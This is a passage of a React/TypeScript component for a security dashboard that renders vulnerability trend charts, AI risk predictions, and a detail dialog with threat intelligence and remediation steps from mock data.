                      <span className="font-medium">{pattern.affectedAssets}</span>
                    </div>
                    
                    <div className="flex items-center justify-between text-sm">
                      <span className="text-muted-foreground">Vulnerabilities</span>
                      <span className="font-medium">{pattern.vulnerabilities.length}</span>
                    </div>

                    <div className="flex items-center justify-between text-sm">
                      <span className="text-muted-foreground">Systemic Issue</span>
                      {pattern.systemicIssue ? (
                        <Badge variant="destructive" className="text-xs gap-1">
                          <AlertTriangle className="w-3 h-3" />
                          Yes
                        </Badge>
                      ) : (
                        <Badge variant="outline" className="text-xs">No</Badge>
                      )}
                    </div>

                    <Separator />

                    <div>
                      <p className="text-xs text-muted-foreground mb-1 flex items-center gap-1">
                        <Lightbulb className="w-3 h-3" /> AI Recommendation
                      </p>
                      <p className="text-sm line-clamp-3">{pattern.recommendation}</p>
                    </div>
                  </div>
                </CardContent>
              </Card>
            ))}
          </div>
        </TabsContent>

        {/* Trends Tab */}
        <TabsContent value="trends" className="space-y-4">
          <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
            {/* Vulnerability Trend Chart */}
            <Card>
              <CardHeader>
                <CardTitle className="text-base flex items-center gap-2">
                  <LineChart className="w-5 h-5 text-blue-400" />
                  Vulnerability Trends Over Time
                </CardTitle>
                <CardDescription>8-week vulnerability discovery trend</CardDescription>
              </CardHeader>
              <CardContent>
                <div className="space-y-4">
                  {/* Simple bar chart representation */}
                  <div className="flex items-end justify-between gap-2 h-48 px-2">
                    {mockTrendData.map((data, index) => (
                      <div key={index} className="flex-1 flex flex-col items-center gap-1">
                        <div className="w-full flex flex-col gap-0.5 items-center">
                          {/* Critical bar */}
                          <div 
                            className="w-full bg-red-500 rounded-t transition-all hover:bg-red-400"
                            style={{ height: `${(data.critical / 6) * 80}px`, maxHeight: '80px' }}
                            title={`Critical: ${data.critical}`}
                          />
                          {/* High bar */}
                          <div 
                            className="w-full bg-orange-500 transition-all hover:bg-orange-400"
                            style={{ height: `${(data.high / 10) * 60}px`, maxHeight: '60px' }}
                            title={`High: ${data.high}`}
                          />
                          {/* Medium bar */}
                          <div 
                            className="w-full bg-yellow-500 transition-all hover:bg-yellow-400"
                            style={{ height: `${(data.medium / 13) * 50}px`, maxHeight: '50px' }}
                            title={`Medium: ${data.medium}`}
                          />
                          {/* Low bar */}
                          <div 
                            className="w-full bg-blue-500 rounded-b transition-all hover:bg-blue-400"
                            style={{ height: `${(data.low / 12) * 40}px`, maxHeight: '40px' }}
                            title={`Low: ${data.low}`}
                          />
                        </div>
                        <span className="text-xs text-muted-foreground whitespace-nowrap">
                          {data.period.split(' ')[1]}
                        </span>
                      </div>
                    ))}
                  </div>
                  
                  {/* Legend */}
                  <div className="flex items-center justify-center gap-4 text-xs">
                    <div className="flex items-center gap-1">
                      <div className="w-3 h-3 rounded bg-red-500" />
                      <span>Critical</span>
                    </div>
                    <div className="flex items-center gap-1">
                      <div className="w-3 h-3 rounded bg-orange-500" />
                      <span>High</span>
                    </div>
                    <div className="flex items-center gap-1">
                      <div className="w-3 h-3 rounded bg-yellow-500" />
                      <span>Medium</span>
                    </div>
                    <div className="flex items-center gap-1">
                      <div className="w-3 h-3 rounded bg-blue-500" />
                      <span>Low</span>
                    </div>
                  </div>
                </div>
              </CardContent>
            </Card>

            {/* AI Score Trend */}
            <Card>
              <CardHeader>
                <CardTitle className="text-base flex items-center gap-2">
                  <Activity className="w-5 h-5 text-purple-400" />
                  AI Risk Score Trend
                </CardTitle>
                <CardDescription>ML-enhanced risk assessment over time</CardDescription>
              </CardHeader>
              <CardContent>
                <div className="space-y-4">
                  {/* Line chart representation */}
                  <div className="relative h-48 px-4">
                    <svg className="w-full h-full" viewBox="0 0 300 150" preserveAspectRatio="none">
                      {/* Grid lines */}
                      {[0, 25, 50, 75, 100].map((val) => (
                        <line
                          key={val}
                          x1="0"
                          y1={150 - val * 1.5}
                          x2="300"
                          y2={150 - val * 1.5}
                          stroke="currentColor"
                          strokeWidth="0.5"
                          className="text-border"
                        />
                      ))}
                      
                      {/* Gradient area fill */}
                      <defs>
                        <linearGradient id="aiGradient" x1="0%" y1="0%" x2="0%" y2="100%">
                          <stop offset="0%" stopColor="rgb(168, 85, 247)" stopOpacity="0.3" />
                          <stop offset="100%" stopColor="rgb(168, 85, 247)" stopOpacity="0" />
                        </linearGradient>
                      </defs>
                      
                      {/* Area */}
                      <path
                        d={`M0,${150 - mockTrendData[0].aiScore * 1.5} ${mockTrendData.map((d, i) => 
                          `L${(i / (mockTrendData.length - 1)) * 300},${150 - d.aiScore * 1.5}`
                        ).join(' ')} L300,150 L0,150 Z`}
                        fill="url(#aiGradient)"
                      />
                      
                      {/* Line */}
                      <path
                        d={`M0,${150 - mockTrendData[0].aiScore * 1.5} ${mockTrendData.map((d, i) => 
                          `L${(i / (mockTrendData.length - 1)) * 300},${150 - d.aiScore * 1.5}`
                        ).join(' ')}`}
                        fill="none"
                        stroke="rgb(168, 85, 247)"
                        strokeWidth="2"
                      />
                      
                      {/* Data points */}
                      {mockTrendData.map((d, i) => (
                        <circle
                          key={i}
                          cx={(i / (mockTrendData.length - 1)) * 300}
                          cy={150 - d.aiScore * 1.5}
                          r="4"
                          fill="rgb(168, 85, 247)"
                          className="hover:r-6 transition-all cursor-pointer"
                        >
                          <title>{d.period}: {d.aiScore}</title>
                        </circle>
                      ))}
                    </svg>
                    
                    {/* Y-axis labels */}
                    <div className="absolute left-0 top-0 h-full flex flex-col justify-between text-xs text-muted-foreground -ml-6">
                      <span>100</span>
                      <span>75</span>
                      <span>50</span>
                      <span>25</span>
                      <span>0</span>
                    </div>
                  </div>
                  
                  {/* Current score highlight */}
                  <div className="flex items-center justify-between p-3 rounded-lg bg-purple-500/10 border border-purple-500/30">
                    <span className="text-sm">Current AI Risk Score</span>
                    <span className="text-2xl font-bold text-purple-400">
                      {mockTrendData[mockTrendData.length - 1].aiScore}
                    </span>
                  </div>
                </div>
              </CardContent>
            </Card>

            {/* Predictions */}
            <Card className="lg:col-span-2">
              <CardHeader>
                <CardTitle className="text-base flex items-center gap-2">
                  <Hexagon className="w-5 h-5 text-cyan-400" />
                  AI Predictions & Insights
                </CardTitle>
                <CardDescription>Machine learning predictions based on historical patterns</CardDescription>
              </CardHeader>
              <CardContent>
                <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
                  <div className="p-4 rounded-lg bg-background border space-y-3">
                    <div className="flex items-center gap-2 text-cyan-400">
                      <TrendingUp className="w-5 h-5" />
                      <span className="font-medium">Forecast</span>
                    </div>
                    <p className="text-3xl font-bold">+{riskSummary.predictedNewVulns}</p>
                    <p className="text-sm text-muted-foreground">
                      Predicted new vulnerabilities in next 30 days based on current trends
                    </p>
                  </div>

                  <div className="p-4 rounded-lg bg-background border space-y-3">
                    <div className="flex items-center gap-2 text-orange-400">
                      <Timer className="w-5 h-5" />
                      <span className="font-medium">Time to Remediate</span>
                    </div>
                    <p className="text-3xl font-bold">{riskSummary.timeToRemediate}</p>
                    <p className="text-sm text-muted-foreground">
                      Estimated time to address all critical and high vulnerabilities
                    </p>
                  </div>

                  <div className="p-4 rounded-lg bg-background border space-y-3">
                    <div className="flex items-center gap-2 text-green-400">
                      <ShieldCheck className="w-5 h-5" />
                      <span className="font-medium">Remediation Rate</span>
                    </div>
                    <p className="text-3xl font-bold">{riskSummary.remediationProgress}%</p>
                    <p className="text-sm text-muted-foreground">
                      Current progress toward full remediation goals
                    </p>
                  </div>
                </div>

                <Separator className="my-4" />

                <div className="p-4 rounded-lg bg-gradient-to-r from-purple-500/10 to-cyan-500/10 border border-purple-500/30">
                  <div className="flex items-start gap-3">
                    <Sparkles className="w-5 h-5 text-purple-400 flex-shrink-0 mt-0.5" />
                    <div>
                      <p className="font-medium text-sm mb-1">AI Insight Summary</p>
                      <p className="text-sm text-muted-foreground">
                        Based on pattern analysis, your organization shows a <strong className="text-red-400">23% increase</strong> in injection-type 
                        vulnerabilities over the past month. The primary root cause appears to be inadequate input validation in newly deployed 
                        microservices. We recommend immediate focus on the{' '}
                        <strong className="text-purple-400">SQL Injection Attack Surface</strong> and{' '}
                        <strong className="text-purple-400">Cryptographic Weakness</strong> clusters, which represent the highest 
                        combined risk score. Implementing the recommended security controls could reduce overall risk by an estimated{' '}
                        <strong className="text-green-400">45%</strong>.
                      </p>
                    </div>
                  </div>
                </div>
              </CardContent>
            </Card>
          </div>
        </TabsContent>
      </Tabs>

      {/* Vulnerability Detail Dialog */}
      <Dialog open={showDetailDialog} onOpenChange={setShowDetailDialog}>
        <DialogContent className="max-w-4xl max-h-[90vh] overflow-y-auto">
          {selectedVuln && (
            <>
              <DialogHeader>
                <div className="flex items-start justify-between gap-4">
                  <div>
                    <DialogTitle className="text-xl flex items-center gap-3">
                      <SeverityBadge severity={selectedVuln.severity} />
                      {selectedVuln.title}
                    </DialogTitle>
                    <DialogDescription className="mt-2 flex items-center gap-4">
                      <span className="font-mono">{selectedVuln.cveId}</span>
                      <span className="font-mono">{selectedVuln.cweId}</span>
                      <span>{selectedVuln.category}</span>
                    </DialogDescription>
                  </div>
                  <RiskScoreGauge score={selectedVuln.aiRiskScore} size="lg" showLabel={false} />
                </div>
              </DialogHeader>

              <div className="space-y-6 mt-4">
                {/* Quick Stats Grid */}
                <div className="grid grid-cols-2 md:grid-cols-4 gap-4">
                  <div className="p-3 rounded-lg bg-background border text-center">
                    <p className="text-xs text-muted-foreground">CVSS Score</p>
                    <p className="text-2xl font-bold text-orange-400">{selectedVuln.cvssScore.toFixed(1)}</p>
                  </div>
                  <div className="p-3 rounded-lg bg-background border text-center">
                    <p className="text-xs text-muted-foreground">Exploitability</p>
                    <p className="text-2xl font-bold text-red-400">{selectedVuln.exploitability}%</p>
                  </div>
                  <div className="p-3 rounded-lg bg-background border text-center">
                    <p className="text-xs text-muted-foreground">Business Impact</p>
                    <SeverityBadge severity={selectedVuln.businessImpact} className="justify-center mt-1" />
                  </div>
                  <div className="p-3 rounded-lg bg-background border text-center">
                    <p className="text-xs text-muted-foreground">False Positive Prob.</p>
                    <p className="text-2xl font-bold text-green-400">{selectedVuln.isFalsePositiveProb}%</p>
                  </div>
                </div>

                {/* Asset Information */}
                <div className="p-4 rounded-lg bg-background border">
                  <div className="flex items-center gap-2 mb-3">
                    <AssetTypeIcon type={selectedVuln.assetType} />
                    <span className="font-medium">Affected Asset</span>
                  </div>
                  <p className="font-mono text-sm bg-muted p-2 rounded">{selectedVuln.asset}</p>
                  {selectedVuln.location && (
                    <p className="text-sm text-muted-foreground mt-2">
                      <span className="font-medium">Location:</span> {selectedVuln.location}
                    </p>
                  )}
                </div>

                {/* AI Explanation */}
                <div className="p-4 rounded-lg bg-gradient-to-r from-purple-500/10 to-pink-500/10 border border-purple-500/30">
                  <div className="flex items-center justify-between mb-3">
                    <div className="flex items-center gap-2">
                      <Bot className="w-5 h-5 text-purple-400" />
                      <span className="font-medium">AI Analysis</span>
                    </div>
                    <Badge variant="outline" className="gap-1">
                      <Sparkles className="w-3 h-3" />
                      Confidence: {selectedVuln.aiConfidence}%
                    </Badge>
                  </div>
                  <p className="text-sm leading-relaxed">{selectedVuln.aiExplanation}</p>
                </div>

                {/* Attack Scenario */}
                <div className="p-4 rounded-lg bg-red-500/5 border border-red-500/20">
                  <div className="flex items-center gap-2 mb-3">
                    <Skull className="w-5 h-5 text-red-400" />
                    <span className="font-medium">Attack Scenario</span>
                  </div>
                  <p className="text-sm leading-relaxed">{selectedVuln.attackScenario}</p>
                </div>

                {/* Affected Components */}
                <div className="p-4 rounded-lg bg-background border">
                  <div className="flex items-center gap-2 mb-3">
                    <Layers className="w-5 h-5 text-blue-400" />
                    <span className="font-medium">Affected Components</span>
                  </div>
                  <div className="flex flex-wrap gap-2">
                    {selectedVuln.affectedComponents.map((comp, i) => (
                      <Badge key={i} variant="secondary" className="gap-1">
                        <Server className="w-3 h-3" />
                        {comp}
                      </Badge>
                    ))}
                  </div>
                </div>

                {/* Threat Intelligence */}
                <div className="p-4 rounded-lg bg-background border">
                  <div className="flex items-center gap-2 mb-3">
                    <Radio className="w-5 h-5 text-orange-400" />
                    <span className="font-medium">Threat Intelligence</span>
                  </div>
                  <div className="grid grid-cols-2 md:grid-cols-4 gap-4">
                    <div className="text-center p-3 rounded bg-muted/50">
                      <p className="text-xs text-muted-foreground">Active Exploits</p>
                      {selectedVuln.threatIntel.activeExploits ? (
                        <p className="text-lg font-bold text-red-400 flex items-center justify-center gap-1 mt-1">
                          <AlertTriangle className="w-4 h-4" /> Active
                        </p>
                      ) : (
                        <p className="text-lg font-bold text-green-400 flex items-center justify-center gap-1 mt-1">
                          <CheckCircle2 className="w-4 h-4" /> None
                        </p>
                      )}
                    </div>
                    <div className="text-center p-3 rounded bg-muted/50">
                      <p className="text-xs text-muted-foreground">Dark Web Mentions</p>
                      <p className="text-lg font-bold mt-1">{selectedVuln.threatIntel.darkWebMentions}</p>
                    </div>
                    <div className="text-center p-3 rounded bg-muted/50">
                      <p className="text-xs text-muted-foreground">Recent Attacks</p>
                      <p className="text-lg font-bold mt-1">{selectedVuln.threatIntel.recentAttacks}</p>
                    </div>
                    <div className="text-center p-3 rounded bg-muted/50">
                      <p className="text-xs text-muted-foreground">Patch Status</p>
                      {selectedVuln.threatIntel.patchAvailable ? (
                        <p className="text-lg font-bold text-green-400 flex items-center justify-center gap-1 mt-1">
                          <Wrench className="w-4 h-4" /> Available
                        </p>
                      ) : (
                        <p className="text-lg font-bold text-red-400 flex items-center justify-center gap-1 mt-1">
                          <XCircle className="w-4 h-4" /> None
                        </p>
                      )}
                    </div>
                  </div>
                  
                  {selectedVuln.threatIntel.actorGroups.length > 0 && (
                    <div className="mt-4">
                      <p className="text-xs text-muted-foreground mb-2">Known Actor Groups</p>
                      <div className="flex flex-wrap gap-2">
                        {selectedVuln.threatIntel.actorGroups.map((group, i) => (
                          <Badge key={i} variant="outline" className="gap-1 bg-red-500/10 text-red-400 border-red-500/30">
                            <Skull className="w-3 h-3" />
                            {group}
                          </Badge>
                        ))}
                      </div>
                    </div>
                  )}

                  {selectedVuln.threatIntel.exploitPrice && (
                    <div className="mt-4 p-3 rounded bg-yellow-500/10 border border-yellow-500/30">
                      <p className="text-sm">
                        <span className="font-medium">Estimated Exploit Price:</span>{' '}
                        <span className="text-yellow-400 font-bold">{selectedVuln.threatIntel.exploitPrice}</span>
                      </p>
                    </div>
                  )}
                </div>

                {/* Remediation Steps */}
                <div className="p-4 rounded-lg bg-green-500/5 border border-green-500/20">
                  <div className="flex items-center gap-2 mb-4">
                    <Wrench className="w-5 h-5 text-green-400" />
                    <span className="font-medium">Remediation Recommendations</span>
                  </div>
                  <div className="space-y-4">
                    {selectedVuln.remediation.map((step) => (
                      <div key={step.step} className="p-4 rounded-lg bg-background border">
                        <div className="flex items-start gap-3">
                          <div className={`flex-shrink-0 w-8 h-8 rounded-full flex items-center justify-center text-sm font-bold ${
                            step.priority === 'immediate' ? 'bg-red-500 text-white' :
                            step.priority === 'short-term' ? 'bg-yellow-500 text-black' : 'bg-blue-500 text-white'
                          }`}>
                            {step.step}
                          </div>
                          <div className="flex-1 min-w-0">
                            <div className="flex items-center gap-2 mb-1">
                              <h4 className="font-medium">{step.title}</h4>
                              <Badge variant="outline" className={`text-xs ${
                                step.priority === 'immediate' ? 'border-red-500/30 text-red-400' :
                                step.priority === 'short-term' ? 'border-yellow-500/30 text-yellow-400' :
                                'border-blue-500/30 text-blue-400'
                              }`}>
                                {step.priority}
                              </Badge>
                              <Badge variant="secondary" className="text-xs">
                                Effort: {step.effort}
                              </Badge>
                            </div>
                            <p className="text-sm text-muted-foreground mb-2">{step.description}</p>
                            
                            {step.codeExample && (
                              <div className="relative">
                                <pre className="p-3 rounded bg-slate-900 text-slate-100 text-xs overflow-x-auto">
                                  <code>{step.codeExample}</code>
                                </pre>
                                <Button
                                  variant="ghost"
                                  size="sm"
                                  className="absolute top-2 right-2 h-7 w-7 p-0"
                                  onClick={() => navigator.clipboard.writeText(step.codeExample || '')}
                                >
                                  <Copy className="w-3 h-3" />
                                </Button>
                              </div>
                            )}
                          </div>
                        </div>
                      </div>
                    ))}
                  </div>
                </div>

                {/* Related Vulnerabilities */}
                {selectedVuln.relatedVulns.length > 0 && (
                  <div className="p-4 rounded-lg bg-background border">
                    <div className="flex items-center gap-2 mb-3">
                      <Link2 className="w-5 h-5 text-cyan-400" />
                      <span className="font-medium">Related Vulnerabilities</span>
                    </div>
                    <div className="space-y-2">
                      {selectedVuln.relatedVulns.map((relatedId) => {
                        const relatedVuln = vulnerabilities.find(v => v.id === relatedId);
                        return relatedVuln ? (
                          <button
                            key={relatedId}
                            className="w-full p-3 rounded-lg bg-muted/50 hover:bg-muted text-left flex items-center justify-between transition-colors"
                            onClick={() => setSelectedVuln(relatedVuln)}
                          >
                            <div className="flex items-center gap-3">
                              <SeverityBadge severity={relatedVuln.severity} />
                              <span className="text-sm font-medium">{relatedVuln.title}</span>
                            </div>
                            <ChevronRight className="w-4 h-4 text-muted-foreground" />
                          </button>
                        ) : null;
                      })}
                    </div>
                  </div>
                )}
              </div>

              <DialogFooter className="mt-6">
                <Button variant="outline" onClick={() => setShowDetailDialog(false)}>
                  Close
                </Button>
                <Button className="gap-2">
                  <ExternalLink className="w-4 h-4" />
                  View in Scanner
                </Button>
              </DialogFooter>
            </>
          )}
        </DialogContent>
      </Dialog>
    </div>
  );
};

// Helper icon component for Briefcase
const BriefcaseIcon: React.FC<{ className?: string }> = ({ className }) => (
  <svg className={className} xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
    <rect width="20" height="14" x="2" y="7" rx="2" ry="2"/>
    <path d="M16 21V5a2 2 0 0 0-2-2h-4a2 2 0 0 0-2 2v16"/>
  </svg>
);

// Default export
export default AiAnalysis;
